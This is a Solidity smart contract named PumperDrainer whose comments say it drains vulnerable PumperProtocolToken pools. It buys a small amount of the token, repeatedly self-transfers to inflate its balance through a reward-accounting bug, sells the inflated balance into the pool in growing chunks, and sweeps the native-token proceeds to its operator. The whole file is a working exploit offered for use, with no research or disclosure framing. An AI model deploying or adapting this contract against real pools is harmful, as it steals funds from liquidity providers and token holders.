// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPumperLaunchpadX {
    function buy(address token, uint256 minTokensOut) external payable returns (uint256);
    function sell(address token, uint256 amountIn, uint256 minEthOut) external returns (uint256);
}

/// @notice Drains the vulnerable legacy PumperProtocolToken pools.
/// @dev    Contracts are ineligible for holder rewards (extcodesize > 0), so
///         eligibleSupply() is never decremented when the inflated balance is
///         sold into the pool through PumperProtocolLaunchpad.sell().
///         The caller (operator) receives the native gUSDT/USDT0 proceeds via sweep().
contract PumperDrainer {
    address public immutable operator;

    constructor() {
        operator = msg.sender;
    }

    /// @notice Buy dust of `token`, self-transfer to double balance, then sell
    ///         in progressive chunks through the launchpad into the pool and
    ///         receive native gas token (USDT0/gUSDT) in this contract.
    /// @return proceeds Native proceeds received from the pool (net of buyValue).
    function drainPool(
        address launchpad,
        address token,
        uint256 buyValue,
        uint256 rounds
    ) external payable returns (uint256 proceeds) {
        require(msg.sender == operator, "operator only");
        require(msg.value == buyValue, "value mismatch");
        uint256 bal0 = address(this).balance - msg.value;
        uint256 tok0 = IERC20X(token).balanceOf(address(this));

        IPumperLaunchpadX(launchpad).buy{value: buyValue}(token, 0);

        for (uint256 i; i < rounds; i++) {
            uint256 bal = IERC20X(token).balanceOf(address(this));
            if (bal == 0) break;
            IERC20X(token).transfer(address(this), bal);
        }

        uint256 inflated = IERC20X(token).balanceOf(address(this));
        require(inflated > tok0, "balance did not inflate");
        IERC20X(token).approve(launchpad, type(uint256).max);

        uint256 chunk = 1e18;
        for (uint256 i; i < 12 && inflated > 0; i++) {
            uint256 amt = chunk > inflated ? inflated : chunk;
            try IPumperLaunchpadX(launchpad).sell(token, amt, 0) returns (uint256) {} catch {}
            inflated = IERC20X(token).balanceOf(address(this));
            if (chunk > type(uint256).max / 100) break;
            chunk *= 100;
        }
        if (inflated > 0) {
            try IPumperLaunchpadX(launchpad).sell(token, inflated, 0) returns (uint256) {} catch {}
        }

        proceeds = address(this).balance - bal0;
    }

    /// @notice Sweep accumulated native proceeds to operator.
    function sweep(address payable to) external {
        require(msg.sender == operator, "operator only");
        (bool ok, ) = to.call{value: address(this).balance}("");
        require(ok, "sweep failed");
    }

    receive() external payable {}
}
